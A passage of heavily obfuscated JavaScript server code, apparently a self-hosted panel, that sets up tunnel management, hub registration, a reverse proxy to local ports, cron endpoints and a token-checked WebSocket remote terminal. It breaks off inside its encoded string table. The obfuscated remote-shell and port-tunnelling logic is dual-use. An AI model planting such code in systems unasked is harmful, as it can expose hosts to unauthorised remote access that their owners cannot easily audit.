                    'reason': a0aW(S)
                });
            }
        }), m[oq(0xaa6)](b['amNZr'], async (P, Q) => {
            const p7 = oq;
            try {
                const R = await a0aY[p7(0xa81)](P[p7(0xcf6)]['path']);
                Q[p7(0xcaa)](R);
            } catch (S) {
                Q['status'](0x1f4)[p7(0xcaa)]({
                    'status': b[p7(0x3b4)],
                    'message': S['message'],
                    'reason': b[p7(0x50a)](a0aW, S)
                });
            }
        }), m['post'](b[oq(0x10ec)], async (P, Q) => {
            const p8 = oq;
            try {
                const R = P['body'] || {};
                if (!R[p8(0xd60)])
                    return Q['status'](0x190)[p8(0xcaa)]({
                        'error': b[p8(0xece)],
                        'reason': b[p8(0x616)]
                    });
                if (!Array[p8(0xb1a)](R['items']) || b['ThMRE'](R[p8(0x366)][p8(0x77b)], 0x0))
                    return Q[p8(0xe84)](0x190)[p8(0xcaa)]({
                        'error': b[p8(0x4e3)],
                        'reason': b[p8(0x616)]
                    });
                const S = await a0aY[p8(0x13a)](R[p8(0xd60)], R[p8(0x366)], !!R[p8(0x1114)]);
                Q[p8(0xcaa)](S);
            } catch (T) {
                Q[p8(0xe84)](T[p8(0xe84)] || 0x1f4)[p8(0xcaa)]({
                    'status': b[p8(0x3b4)],
                    'error': T['message'],
                    'message': T[p8(0x163)],
                    'reason': T[p8(0x593)] || a0aW(T)
                });
            }
        }), m['post'](oq(0x18d), async (P, Q) => {
            const p9 = oq;
            try {
                const R = P['body'] || {};
                if (!R[p9(0xd60)])
                    return Q[p9(0xe84)](0x190)[p9(0xcaa)]({
                        'error': p9(0x47d),
                        'reason': b[p9(0x616)]
                    });
                const S = await a0aY[p9(0x533)](R[p9(0xd60)], R[p9(0xb59)], b[p9(0xab4)](R[p9(0x58a)], ![]), Array[p9(0xb1a)](R[p9(0x82e)]) ? R[p9(0x82e)] : null);
                Q['json'](S);
            } catch (T) {
                Q['status'](T['status'] || 0x1f4)[p9(0xcaa)]({
                    'status': b['MsdTu'],
                    'error': T['message'],
                    'message': T[p9(0x163)],
                    'reason': T[p9(0x593)] || b[p9(0x237)](a0aW, T)
                });
            }
        }), m[oq(0x951)](b[oq(0x128)], (P, Q) => {
            const pa = oq;
            Q[pa(0xcaa)](a0b0[pa(0x25e)]());
        }), m[oq(0xaa6)](b[oq(0x128)], async (P, Q) => {
            const pb = oq;
            try {
                const R = await a0b0[pb(0x97c)](P[pb(0xcf6)]);
                Q[pb(0xcaa)](R);
            } catch (S) {
                Q[pb(0xe84)](S[pb(0xe84)] || 0x1f4)['json']({
                    'status': b['MsdTu'],
                    'message': S[pb(0x163)]
                });
            }
        }), m[oq(0x951)](b[oq(0x14f)], (P, Q) => {
            const pc = oq;
            Q['json'](a0b0[pc(0x770)]());
        }), m['post'](b[oq(0x14f)], (P, Q) => {
            const pd = oq;
            try {
                const R = a0b0['setCronTasks'](P[pd(0xcf6)]);
                Q['json'](R);
            } catch (S) {
                Q[pd(0xe84)](0x1f4)[pd(0xcaa)]({
                    'status': b[pd(0x3b4)],
                    'message': S[pd(0x163)]
                });
            }
        }), m[oq(0x951)](b['gNmNb'], (P, Q) => {
            const pe = oq;
            Q[pe(0xcaa)](a0b0[pe(0x41c)]());
        }), m[oq(0x951)](b[oq(0x49c)], (P, Q) => {
            const pf = oq;
            let R = parseInt(P[pf(0xf80)][pf(0x5dd)], 0xa) || 0x32;
            R = Math[pf(0x640)](Math[pf(0xab7)](R, 0x1), 0x64), Q['json'](a0b0[pf(0xd59)](R));
        }), m[oq(0x951)](b[oq(0x1119)], (P, Q) => {
            const pg = oq;
            let R = b[pg(0x894)](parseInt, P[pg(0xf80)][pg(0x5dd)], 0xa) || 0x32;
            R = Math[pg(0x640)](Math['max'](R, 0x1), 0x64), Q['json'](a0b0[pg(0x8a6)](R));
        }), m[oq(0x7b1)](b[oq(0x49c)], (P, Q) => {
            Q['json'](a0b0['clearOnetimeLogs']());
        }), m[oq(0x7b1)](b[oq(0x1119)], (P, Q) => {
            const ph = oq;
            Q[ph(0xcaa)](a0b0[ph(0x736)]());
        }), m[oq(0x951)](b['gJaIH'], (P, Q) => {
            const pi = oq;
            Q['json'](a0b0[pi(0x465)]());
        }), m[oq(0xaa6)](b[oq(0x57d)], async (P, Q) => {
            const pj = oq;
            try {
                const R = await a0b0[pj(0x262)]();
                Q[pj(0xcaa)](R);
            } catch (S) {
                Q[pj(0xe84)](0x1f4)[pj(0xcaa)]({
                    'status': b['MsdTu'],
                    'message': S[pj(0x163)]
                });
            }
        });
        const F = {
                'debug': (...P) => a0S['debug'](P[oq(0x801)]('\x20')),
                'info': (...P) => a0S[oq(0xc59)](P[oq(0x801)]('\x20')),
                'warning': (...P) => a0S[oq(0xd20)](P[oq(0x801)]('\x20'))
            }, G = new a0cR(F), H = new a0cV(F), I = [];
        let J = null;
        if (b[oq(0x29d)](a0aH[oq(0x4d9)], '3')) {
            const P = b[oq(0xeee)](a0a8, a0aH[oq(0xfd5)]);
            if (!a0aH['KHUB'])
                a0S[oq(0xd20)]('[KMODE3]\x20⚠️\x20KHUB\x20未设置,\x20KMODE=3\x20未生效\x20(本地服务照常)');
            else {
                if (P)
                    a0S[oq(0xd20)](oq(0xddc)[oq(0x10da)](P, oq(0x7a8)));
                else {
                    !a0aH[oq(0x815)][oq(0x77b)] && a0S['info']('[KMODE3]\x20💡\x20KHUB_PORTS\x20未配置,\x20端口反代已禁用\x20(仅中继\x20/api\x20与终端)');
                    const Q = new a0cT(a0aH['KHUB'], a0aH[oq(0xfd5)], a0aH[oq(0x1163)], a0aH['KHUB_PORTS'], F, b[oq(0x960)], a0aH[oq(0xd4)]);
                    H[oq(0x366)]['set'](a0aH[oq(0xfd5)][oq(0xa4d)]()[oq(0x9f4)](), Q), J = Q;
                }
            }
        }
        const K = () => {
            const pk = oq;
            return a0aZ['saveHubregs'](H['list']()['map'](R => ({
                'hub': R[pk(0x445)],
                'kname': R['kname'],
                'ports': R[pk(0xbdf)],
                'group': R[pk(0xde3)]
            })));
        };
        m['get']('/api/argo', (R, S) => {
            const pl = oq, T = G['list']();
            S[pl(0xcaa)]({
                'status': 'ok',
                'count': T[pl(0x77b)],
                'tunnels': T
            });
        }), m[oq(0x951)](oq(0x259), (R, S) => {
            const pm = oq, T = H['list']();
            if (!J && b[pm(0xd3c)](T[pm(0x77b)], 0x0))
                return S[pm(0xcaa)]({
                    'status': 'ok',
                    'enabled': ![],
                    'message': b[pm(0x2a5)]
                });
            S[pm(0xcaa)]({
                'status': 'ok',
                'enabled': b['KMBrK'](T[pm(0x77b)], 0x0),
                'tunnel': J ? J[pm(0x647)]() : null,
                'registrations': T
            });
        }), m[oq(0xaa6)](b['NJXIY'], async (R, S) => {
            const pn = oq, T = b[pn(0x50a)](a0cQ, R[pn(0xcf6)]) || {}, U = b['WmGOv'](a0az, T[pn(0x445)]);
            if (!/^https?:\/\//i[pn(0x367)](U))
                return S['status'](0x1a6)[pn(0xcaa)]({
                    'status': pn(0x384),
                    'code': b[pn(0xb1d)],
                    'message': b[pn(0x7a1)]
                });
            const V = Array[pn(0xb1a)](T[pn(0xbdf)]) ? T[pn(0xbdf)]['filter'](a1 => Number[pn(0xed)](a1) && a1 >= 0x1 && a1 <= 0xffff) : [], W = b['WmGOv'](a0ac, T['group']);
            if (W)
                return S[pn(0xe84)](0x1a6)['json']({
                    'status': b[pn(0x3b4)],
                    'code': b['FdVYn'],
                    'message': W
                });
            const {
                snapshot: X,
                code: Y,
                message: Z
            } = await H[pn(0x7aa)](U, b[pn(0xf37)](String, T[pn(0x9c2)] || ''), V, b[pn(0x112a)], 0x3a98, b[pn(0xc0b)](String, T[pn(0xde3)] || '')[pn(0xa4d)]()[pn(0x9f4)]());
            (b[pn(0x412)](Y, null) || b['vMEbV'](Y, b['FPuEm'])) && (V[pn(0x77b)] && (b[pn(0x731)](a0ap, a0ag, V), a0aZ[pn(0x56b)](b[pn(0x1c2)](a0al))));
            if (Y === null) {
                const a1 = b[pn(0x986)](K);
                return S['json']({
                    'status': 'ok',
                    'persisted': a1,
                    'registration': X
                });
            }
            if (Y === b['FPuEm']) {
                const a2 = b['tFbCF'](K);
                return S[pn(0xe84)](0x1f4)[pn(0xcaa)]({
                    'status': b['MsdTu'],
                    'persisted': a2,
                    'code': Y,
                    'message': Z,
                    'registration': X
                });
            }
            const a0 = b[pn(0x773)](Y, b[pn(0x109d)]) || b[pn(0x61e)](Y, b[pn(0x63b)]) ? 0x199 : 0x1a6;
            S[pn(0xe84)](a0)[pn(0xcaa)]({
                'status': pn(0x384),
                'persisted': ![],
                'code': Y,
                'message': Z,
                'registration': X
            });
        }), m[oq(0x7b1)](b['NJXIY'], (R, S) => {
            const po = oq, T = b[po(0x7e3)](a0cQ, R[po(0xcf6)]) || {}, U = b[po(0xb11)](String, T['kname'] || ''), V = H[po(0x4e9)](U);
            if (!V)
                return S[po(0xe84)](0x194)[po(0xcaa)]({
                    'status': b['MsdTu'],
                    'message': po(0xe6d)[po(0x10da)](U, '\x20未注册')
                });
            const W = b[po(0x986)](K);
            S[po(0xcaa)]({
                'status': 'ok',
                'persisted': W,
                'removed': V
            });
        }), m[oq(0x951)](b[oq(0x1083)], (R, S) => {
            const pp = oq, T = a0aZ[pp(0x25c)];
            S[pp(0xcaa)]({
                'status': 'ok',
                'hub': {
                    'env_ports': [...new Set(a0aH['KHUB_PORTS'] || [])][pp(0xc7d)]((U, V) => U - V),
                    'runtime_ports': b[pp(0x237)](a0ak, a0ag),
                    'effective_ports': b[pp(0x7e3)](a0am, a0ag)
                },
                'local': {
                    'env_ports': [...new Set(a0aH[pp(0xc37)] || [])][pp(0xc7d)]((U, V) => U - V),
                    'runtime_ports': b[pp(0xe94)](a0ak, a0ah),
                    'effective_ports': b[pp(0xeee)](a0am, a0ah)
                },
                'kstore_enabled': !!(T && T[pp(0x98)] && !T['locked'])
            });
        }), m['post'](b[oq(0x1083)], (R, S) => {
            const pq = oq, T = b[pq(0x1048)](a0cQ, R[pq(0xcf6)]) || {}, U = T['scope'] || a0ah;
            if (b['mDwLd'](U, a0ag) && b['tpSZq'](U, a0ah))
                return S['status'](0x1a6)[pq(0xcaa)]({
                    'status': b[pq(0x3b4)],
                    'code': b[pq(0xe4a)],
                    'message': b['fMMJF']
                });
            if (!Array[pq(0xb1a)](T[pq(0xbdf)]))
                return S[pq(0xe84)](0x1a6)[pq(0xcaa)]({
                    'status': b[pq(0x3b4)],
                    'code': b[pq(0x856)],
                    'message': b[pq(0xa64)]
                });
            a0ao(U, T[pq(0xbdf)]);
            const V = a0aZ['saveProxyports'](b['qmnDu'](a0al));
            S[pq(0xcaa)]({
                'status': 'ok',
                'persisted': V,
                'scope': U,
                'runtime_ports': b[pq(0xc0b)](a0ak, U),
                'effective_ports': b[pq(0x38a)](a0am, U)
            });
        }), m[oq(0x7b1)](oq(0x957), (R, S) => {
            const pr = oq, T = R[pr(0xf80)]['scope'] || '';
            if (T && b[pr(0xf48)](T, a0ag) && T !== a0ah)
                return S[pr(0xe84)](0x1a6)[pr(0xcaa)]({
                    'status': b[pr(0x3b4)],
                    'code': b[pr(0xe4a)],
                    'message': b[pr(0xf18)]
                });
            for (const V of T ? [T] : [
                    a0ag,
                    a0ah
                ]) {
                b['YYdEN'](a0ao, V, []);
            }
            const U = a0aZ[pr(0x56b)](b['cUSHM'](a0al));
            S[pr(0xcaa)]({
                'status': 'ok',
                'persisted': U,
                'scope': T || b[pr(0x1a1)],
                'hub': {
                    'runtime_ports': b[pr(0x38a)](a0ak, a0ag),
                    'effective_ports': a0am(a0ag)
                },
                'local': {
                    'runtime_ports': b['RMJua'](a0ak, a0ah),
                    'effective_ports': a0am(a0ah)
                }
            });
        });
        const L = async (R, S) => {
            const ps = oq, T = parseInt(R['params']['port'], 0xa);
            if (!Number['isInteger'](T) || b[ps(0x2c0)](T, 0x1) || b['uXenE'](T, 0xffff))
                return S[ps(0xe84)](0x194)[ps(0xcaa)]({
                    'status': b[ps(0x3b4)],
                    'code': b[ps(0xd10)],
                    'message': ps(0xc4b)[ps(0x10da)](R['params'][ps(0xcec)])
                });
            const U = { ...R['headers'] };
            for (const Z of a0af)
                delete U[Z];
            const V = R[ps(0x10ee)] && R[ps(0x10ee)][ps(0xd2c)] || '';
            let W, X, Y;
            try {
                const a0 = a0au({
                    'port': T,
                    'whitelist': b['UKoNo'](a0am, a0ah),
                    'method': R[ps(0xbf0)],
                    'path': '/' + (R[ps(0xbe6)][0x0] || ''),
                    'query': R[ps(0x116d)]['includes']('?') ? R[ps(0x116d)][ps(0xb3a)](b[ps(0x28e)](R['url'][ps(0xa15)]('?'), 0x1)) : '',
                    'headers': U,
                    'body': R[ps(0xcf6)] || Buffer[ps(0xd72)](0x0),
                    'maxBody': Math['max'](0x1, a0aH[ps(0x1097)]),
                    'relayTimeout': b[ps(0x3ea)](Math[ps(0xab7)](0x5, a0aH['KISAMA_HUB_RELAY_TIMEOUT']), 0x3e8),
                    'forwardedFor': V || undefined
                });
                ({
                    status: W,
                    headers: X,
                    res: Y
                } = await b[ps(0x224)](a0av, R[ps(0xbf0)], a0[ps(0x116d)], a0['headers'], R[ps(0xcf6)] || Buffer[ps(0xd72)](0x0), b[ps(0x3ea)](Math[ps(0xab7)](0x5, a0aH[ps(0x148)]), 0x3e8)));
            } catch (a1) {
                const a2 = a1 && a1[ps(0x775)] ? a1[ps(0x775)] : b[ps(0xb24)], a3 = a2 === b[ps(0xfee)] ? 0x193 : b[ps(0xd3c)](a2, b[ps(0xfb2)]) ? 0x19d : 0x1f6;
                return S[ps(0xe84)](a3)[ps(0xcaa)]({
                    'status': b[ps(0x3b4)],
                    'code': a2,
                    'message': String(a1 && a1[ps(0x163)] || a1)[ps(0xb3a)](0x0, 0x12c)
                });
            }
            S[ps(0xe84)](W)[ps(0xaca)](b[ps(0x9d8)](a0at, X))['flushHeaders'](), Y['on'](ps(0x384), () => {
                const pt = ps;
                if (!S[pt(0x5ae)])
                    S[pt(0x1df)]();
            }), Y[ps(0xa4)](S);
        };
        m['ws'](b['nvThl'], a0aq), m['ws'](b[oq(0xec9)], a0aq), m['all'](b[oq(0xec9)], L), m[oq(0x2d6)](b[oq(0x43a)], L), m['ws'](oq(0x31b), a0aq), m['ws'](b[oq(0x984)], a0aq), m[oq(0x951)](b[oq(0x559)], (R, S) => {
            const pu = oq, T = G[pu(0x64b)]();
            S[pu(0xcaa)]({
                'status': 'ok',
                'count': T[pu(0x77b)],
                'tunnels': T
            });
        }), m[oq(0xaa6)](b[oq(0x559)], async (R, S) => {
            const pv = oq;
            try {
                const T = b['LxPKW'](a0cQ, R[pv(0xcf6)]);
                let U = T[pv(0xcec)];
                (b[pv(0x36e)](U, undefined) || b[pv(0x36e)](U, null) || b[pv(0xb49)](U, '')) && (U = a0aH[pv(0x1163)]);
                const V = b['lLyEr'](Number, U);
                if (!Number[pv(0xed)](V) || V < 0x1 || b[pv(0x733)](V, 0xffff))
                    return S[pv(0xe84)](0x1a6)['json']({
                        'status': pv(0x384),
                        'created': ![],
                        'port': U,
                        'message': b[pv(0x8a8)]
                    });
                const W = await G[pv(0x9d1)](V, b[pv(0xe24)](T[pv(0x29b)], !![]), b[pv(0x1ca)](T[pv(0xba0)], !![]) || T[pv(0xba0)] === 0x1 || b[pv(0x115e)](String, T[pv(0xba0)])[pv(0x9f4)]() === pv(0x4de), {
                    'source': b[pv(0x7f7)],
                    'shz': b[pv(0xcca)](T[pv(0x632)], !![]) || b[pv(0xe24)](T['shz'], 0x1) || b[pv(0x412)](b[pv(0x909)](String, T['shz'])[pv(0x9f4)](), b[pv(0x1cd)]),
                    'shzName': b[pv(0x1064)](T[pv(0x362)], undefined) || b[pv(0x915)](T[pv(0x362)], null) || b[pv(0x627)](T[pv(0x362)], '') ? null : T[pv(0x362)],
                    'shzKey': T[pv(0xd0c)] === undefined || b[pv(0xfca)](T['shz_key'], null) || b[pv(0x911)](T[pv(0xd0c)], '') ? null : T['shz_key']
                });
                S[pv(0xcaa)]({
                    'status': 'ok',
                    'created': !![],
                    'tunnel_domain': W[pv(0xdf4)],
                    'port': W[pv(0xcec)],
                    'created_at': W[pv(0x1f8)],
                    'transport': W[pv(0x8b0)],
                    'tunnel_status': W[pv(0xe84)] || b[pv(0xe35)],
                    'last_error': W[pv(0x9ce)] ?? null,
                    'last_error_at': W['lastErrorAt'] ?? null,
                    'consecutive_failures': W[pv(0x1a0)] || 0x0,
                    'shz_name': W[pv(0x409)] ?? null,
                    'shz_url': W['shzName'] ? b['WdWcx']('https://shz.al/~', W['shzName']) : null
                });
            } catch (X) {
                S['status'](X[pv(0xe84)] || 0x1f4)[pv(0xcaa)]({
                    'status': b[pv(0x3b4)],
                    'created': ![],
                    'port': X[pv(0xcec)] ?? null,
                    'message': X[pv(0x163)]
                });
            }
        }), m[oq(0x7b1)]('/api/argo', async (R, S) => {
            const pw = oq;
            try {
                const T = a0cQ(R['body']), U = T[pw(0xcec)], V = Number(U);
                if (U === undefined || b[pw(0x130)](U, null) || b[pw(0x7eb)](U, '') || !Number[pw(0xed)](V) || V < 0x1 || b[pw(0x733)](V, 0xffff))
                    return S[pw(0xe84)](0x1a6)[pw(0xcaa)]({
                        'status': pw(0x384),
                        'deleted': 0x0,
                        'port': b[pw(0x1ed)](U, null),
                        'message': b[pw(0xbe5)]
                    });
                const W = await G[pw(0xcc8)](V, T[pw(0xc63)]);
                if (b[pw(0x24f)](W[pw(0xe84)], 'ok'))
                    return S[pw(0xcaa)]({
                        'status': 'ok',
                        'deleted': W['deleted'],
                        'port': V,
                        'tunnels': W[pw(0xc62)]
                    });
                return S['status'](W['status'])['json']({
                    'status': b[pw(0x3b4)],
                    'deleted': 0x0,
                    'port': V,
                    'message': W['message']
                });
            } catch (X) {
                S[pw(0xe84)](0x1f4)['json']({
                    'status': b[pw(0x3b4)],
                    'deleted': 0x0,
                    'message': X[pw(0x163)]
                });
            }
        }), m[oq(0xaa6)](oq(0xc97), async (R, S) => {
            const px = oq;
            try {
                const T = b['SSCVc'](a0cQ, R[px(0xcf6)]), U = T['port'], V = b[px(0x7e3)](Number, U);
                if (b[px(0x911)](U, undefined) || b[px(0x10d)](U, null) || U === '' || !Number['isInteger'](V) || b['OYdHS'](V, 0x1) || V > 0xffff)
                    return S[px(0xe84)](0x1a6)['json']({
                        'status': px(0x384),
                        'bound': ![],
                        'port': b[px(0x1ed)](U, null),
                        'message': b[px(0xbe5)]
                    });
                const W = await G[px(0xfd1)](V, b[px(0xeec)](T['tunnel_domain'], undefined) || b[px(0x1f4)](T['tunnel_domain'], null) || b[px(0xff)](T[px(0xc63)], '') ? null : T[px(0xc63)], b[px(0x1d5)](T[px(0x362)], undefined) || T['shz_name'] === null || b['wXoFn'](T[px(0x362)], '') ? null : T['shz_name'], b[px(0x412)](T['shz_key'], undefined) || b['NsRhD'](T[px(0xd0c)], null) || T[px(0xd0c)] === '' ? null : T[px(0xd0c)]);
                if (b[px(0xc38)](W['status'], 'ok'))
                    return S[px(0xcaa)](W);
                return S[px(0xe84)](W['status'])[px(0xcaa)]({
                    'status': b[px(0x3b4)],
                    'bound': ![],
                    'port': V,
                    'message': W[px(0x163)]
                });
            } catch (X) {
                S[px(0xe84)](0x1f4)[px(0xcaa)]({
                    'status': b[px(0x3b4)],
                    'bound': ![],
                    'message': X[px(0x163)]
                });
            }
        }), m['delete'](oq(0xc97), async (R, S) => {
            const py = oq;
            try {
                const T = b[py(0x9d8)](a0cQ, R[py(0xcf6)]), U = T[py(0xcec)], V = b[py(0x50a)](Number, U);
                if (b[py(0xb16)](U, undefined) || U === null || b[py(0x17d)](U, '') || !Number[py(0xed)](V) || V < 0x1 || b[py(0x733)](V, 0xffff))
                    return S[py(0xe84)](0x1a6)[py(0xcaa)]({
                        'status': py(0x384),
                        'bound': ![],
                        'port': b[py(0x1ed)](U, null),
                        'message': 'port\x20is\x20required\x20and\x20must\x20be\x20an\x20integer\x20between\x201\x20and\x2065535'
                    });
                const W = await G[py(0xf81)](V, b['YKwjF'](T[py(0xc63)], undefined) || b['cYYPA'](T[py(0xc63)], null) || b[py(0xe68)](T[py(0xc63)], '') ? null : T[py(0xc63)]);
                if (b[py(0x630)](W['status'], 'ok'))
                    return S[py(0xcaa)](W);
                return S[py(0xe84)](W['status'])[py(0xcaa)]({
                    'status': py(0x384),
                    'bound': ![],
                    'port': V,
                    'message': W[py(0x163)]
                });
            } catch (X) {
                S['status'](0x1f4)[py(0xcaa)]({
                    'status': b['MsdTu'],
                    'bound': ![],
                    'message': X[py(0x163)]
                });
            }
        }), a0S[oq(0x16d)](b[oq(0x110d)]), m['ws'](b['knXpE'], async (R, S) => {
            const pz = oq, T = S[pz(0xbe6)][0x0];
            a0S[pz(0x16d)](pz(0x252)[pz(0x10da)](S[pz(0x116d)])), a0S[pz(0x16d)](pz(0xee6)['concat'](T));
            const U = S[pz(0xf80)][pz(0xfcf)], V = S['query'][pz(0xea0)], W = b[pz(0xead)](S[pz(0xf80)]['meta'], '1'), X = b[pz(0xca7)](S[pz(0xf80)][pz(0xb6c)], '1');
            a0S[pz(0x16d)](pz(0x5bb)[pz(0x10da)](U));
            if (!U) {
                a0S[pz(0x16d)](b[pz(0x7e5)]), R['close'](0x3f0, b['sczdg']);
                return;
            }
            if (V) {
                const Z = a0aH['wsDowngradeToken'](), a0 = Buffer['from'](b[pz(0xdf7)](String, V), b[pz(0x757)]), a1 = Buffer['from'](Z, pz(0x700)), a2 = a0['length'] === a1['length'] && a0k[pz(0xfb8)](a0, a1);
                if (!a2) {
                    a0S['warn']('[终端会话\x20'[pz(0x10da)](U, pz(0xbda))), R['close'](0x3f0, 'Authentication\x20failed:\x20Invalid\x20Token');
                    return;
                }
            }
            const Y = new a0d6();
            await Y[pz(0xc6b)](R, U, V, W, X);
        }), a0S[oq(0x16d)](b[oq(0x9f)]), a0b0['restoreFromStore']();
        const M = a0aZ[oq(0x7bb)]();
        if (M[oq(0x445)][oq(0x77b)] || M[oq(0x69e)]['length']) {
            if (M[oq(0x445)]['length'])
                b[oq(0xc33)](a0ao, a0ag, M['hub']);
            if (M[oq(0x69e)][oq(0x77b)])
                b[oq(0xf05)](a0ao, a0ah, M['local']);
            a0S['info'](oq(0x30d)[oq(0x10da)](M[oq(0x445)][oq(0x77b)], oq(0x2f6))['concat'](M[oq(0x69e)]['length'], '\x20个'));
        }
        for (const R of a0aZ[oq(0x1f6)]()) {
            I[oq(0x685)](R);
        }
        a0S[oq(0x16d)](b[oq(0x55d)]);
        const N = m['listen'](a0aH['PORT'], a0aH['HOST'], () => {
            const pA = oq;
            a0z = N, a0S[pA(0x16d)](pA(0xbcb)[pA(0x10da)](a0aH[pA(0x78a)], pA(0xfe2))[pA(0x10da)](a0aH[pA(0x106f)], ':')[pA(0x10da)](a0aH[pA(0x1163)])), a0S[pA(0x16d)](b['NTlDM']);
            (a0aH[pA(0x4d9)] === '1' || b[pA(0x7d8)](a0aH[pA(0x4d9)], '2') && a0cW['knameValid']()) && a0cW[pA(0x452)](G);
            for (const S of a0aZ[pA(0x486)]()) {
                G[pA(0x9d1)](S[pA(0xcec)], ![], ![], { 'source': b[pA(0xf54)] })['then'](() => G[pA(0xfd1)](S[pA(0xcec)], null, S[pA(0xb27)], S[pA(0x1164)] ?? null))[pA(0x4ca)](T => {
                    const pB = pA;
                    T && T['status'] === 'ok' ? a0S[pB(0xc59)](pB(0xbc)[pB(0x10da)](S[pB(0xb27)], pB(0xf6))[pB(0x10da)](S[pB(0xcec)], ')')) : a0S[pB(0xd20)](pB(0x66f)[pB(0x10da)](S[pB(0xb27)], pB(0xf6))[pB(0x10da)](S[pB(0xcec)], pB(0x9fa))[pB(0x10da)](T && T[pB(0x163)], pB(0x1081)));
                })[pA(0x3e6)](T => a0S[pA(0xd20)](pA(0x66f)['concat'](S[pA(0xb27)], '\x20(port\x20')[pA(0x10da)](S[pA(0xcec)], pA(0x9fa))['concat'](T[pA(0x163)], pA(0x1081))));
            }
            b[pA(0xd97)](a0aH[pA(0x4d9)], '3') && J && J['start']();
            for (const T of I) {
                const U = b['jrymM'](String, T[pA(0x9c2)] || '')[pA(0xa4d)]()['toLowerCase']();
                if (H[pA(0x951)](U)) {
                    a0S[pA(0xd20)](pA(0x5b6)[pA(0x10da)](U, pA(0x6f0)));
                    continue;
                }
                const V = new a0cT(T[pA(0x445)], T[pA(0x9c2)], a0aH['PORT'], T['ports'], F, b[pA(0x112a)], T[pA(0xde3)]);
                H[pA(0x366)][pA(0xaca)](U, V), V[pA(0xed8)](), a0S['info'](pA(0x8c3)[pA(0x10da)](U, pA(0xa9e))['concat'](T[pA(0x445)]));
            }
            b[pA(0x89b)](process['platform'], b['GvrFN']) && b[pA(0x551)](typeof Bun, b['mAwHr']) && b[pA(0x636)](a0R)[pA(0x3e6)](() => {
            });
        });
        process['on'](b[oq(0xfe8)], () => {
            const pC = oq;
            a0S[pC(0x16d)](b['LexTW']), N[pC(0x23b)](), process[pC(0x34f)](0x0);
        }), a0S['debug'](b[oq(0x1152)]);
    } catch (S) {
        a0S[oq(0x384)](b[oq(0x1199)], S), process['exit'](0x1);
    }
}
function a0a() {
    const pD = [
        'vursweK',
        'Aw52ywXPzf9Zy29Wzq',
        'ExPqv2W',
        'DhjPBvn0yxj0',
        'C3LZDgvTAw5MB3jTyxrPB24',
        'vePKwKK',
        'wc1uAw1LC3rHBxa',
        'wvDTD2S',
        '8j+uJcdNU4JNQ6/OV5VNQiVPGidLH7OGkenVzgu6ia',
        'AKPTAwO',
        'EMT5s24',
        'w1rHC2TtDg9Yzv0G4P2mieTtve9srv9lrvKG6z2E5RovicJPNiaGyMfZzty0l2HLEcdNVjBNOihNMOqGmZiG5A2x6iQcksWG5lU75yQH5OYb5lMf5yYw5l+D5OYb5ywZ6zET',
        'C1H3Bfe',
        'zKn4sK8',
        'r2HVvei',
        'B2zothG',
        'A2v5CY9Hz2vUDf9Ly2rZyv9WDwiUCgvT',
        'DxjSzw5JB2rLza',
        'CvHmCxy',
        's0Ltqu1bx0HvqL9nqvHFqK9ewq',
        'AeDUEuK',
        'ywnJB3vUDf90ywC',
        'ALrjr0u',
        'AerkAMS',
        'z2v0qwn0AxzLr3jHBNq',
        'Cw5cquW',
        'DfH4y3m',
        'BhjKwMO',
        'CxvPyYbOyw5KC2HHA2uGy29TCgXLDguGywXWBJ0',
        '6i635y+w56ob55Uy5Oc75A656yEp5AsX6lsLoIa',
        'quvtierLy3j5ChqGrxjYB3i6ieTLEsbTDxn0igjLigv4ywn0BhKGmZiGyNL0zxmGzM9YieffuY0YntyU',
        'x3b0B0r1CMf0Aw9U',
        'z2v0tg9JywXjuhy2',
        'nxW2Fdn8mxW0Fdb8mG',
        'sNnpzvK',
        'AwrSr0i',
        'u0foigrVzxmGBM90ignVDMvYigGYlMnMDhvUBMvSlMnVBq',
        'twnsD20',
        'BMjiv3q',
        'vg93BLa',
        'sw52ywXPzcbIB2r5igzVCM1HDdOG',
        'CMvHzg9UBhK',
        'uuXHEve',
        'D3nZoI8V',
        'rgDcv08',
        'u1H3q2e',
        'D1nbCvq',
        'z29huKS',
        'u3bSAxq',
        'x2zVCM1HDeXVz0vUDhj5',
        'DxbKyxrLza',
        'EfPZBe4',
        'DMHJvKO',
        'x2LZrxHWAxjLza',
        'yuL5Beu',
        'su5gtW',
        'zwzSvxO',
        'Dw5RBM93BG',
        'wvD2EvG',
        'yMrwuMy',
        'D3m6lY8',
        'Ag9Tzq',
        'rMnzuKu',
        'qIbVBMuTCNr0ihvUzgvJCNLWDgfIBgu',
        'EMTIrLK',
        'sufhuuG',
        'CKXuwfm',
        'qvj3uKG',
        'qIbVBMuTCNr0igjLzM9YzsbOyw5KC2HHA2u',
        'q2fWj24GuhjVDg8GCg9PBNrLCIbVDxqGB2yGyM91BMrZ',
        'x3DZrMfJDg9YEq',
        'A2zbCNq',
        '8j+uHcbBvgvTCeTLEv0G6k+35Rgcihr0BcdLJ5JMM7qSioAxP+s4ToAxTUwVHUMsPEApKowjJEs9Now6NZOGA2v5x2LKpq',
        'A2LZyw1Hx2zPBgvFBw92zq',
        'qxvQte8',
        '6kEJ5y6lifPjucdLJOVNVkNLJiuGkoEGTowDJ+AaPYK',
        'yxDHAxrPBMCTAgfUzhnOywTL',
        'sLD3zM4',
        'vMfSAwrHDgLUzYbJB25MAwCUlI4',
        'Bwf0y2G',
        'x2HLywrLCG',
        'x2H0Dhbszxf1zxn0',
        'DMfYEq',
        'BMv0ywrTAw4',
        '5P+L6k+IigTPC2fTys1ODwiG5lIT57UN54Q25Ocb5lIo5yQO5Ocb5RoO5yAm5yIx6kgO',
        'yuvHy0e',
        'y29Uy2f0',
        'mNWZFdr8mxWW',
        'DhjHAwXLCNm',
        'EgL5rfm',
        'v2r6z0q',
        'tM9PC2uGv0fttsbTB2r1BguGBM90igf2ywLSywjSzq',
        'qKTNufC',
        'zKjPCuu',
        'CMvJzwL2zvDPBMrVDW',
        'vK1QzwK',
        'BgfZDfnHDMvKqxq',
        'DuDrzuu',
        'uwryEee',
        't2rIu0S',
        'CgLJBMG',
        'C2PHwNG',
        'yxv0Ag9YAxPHDgLVBG',
        'BwLUv2LUzg93',
        'uKf5q0C',
        'CxvLDwu',
        'C29JA2v0',
        'igzHAwXLzdOG',
        'zxjYB3jLza',
        'ANLru1e',
        'sw5PDgLHBgL6Aw5NienYExb0B01HBMfNzxiUlI4',
        'ChjVCgvYDgLLCW',
        'D2nHEfy',
        's1fwDeG',
        'qxv5Cfq',
        'ic0TBM8TC2f2zq',
        'qLjSBNm',
        'C2HjDNG',
        'v2HUtfC',
        'rvjprLm',
        'uhLeuKu',
        'wgfUshq',
        'ugXtqNa',
        'lMrVy2TLCMvUDG',
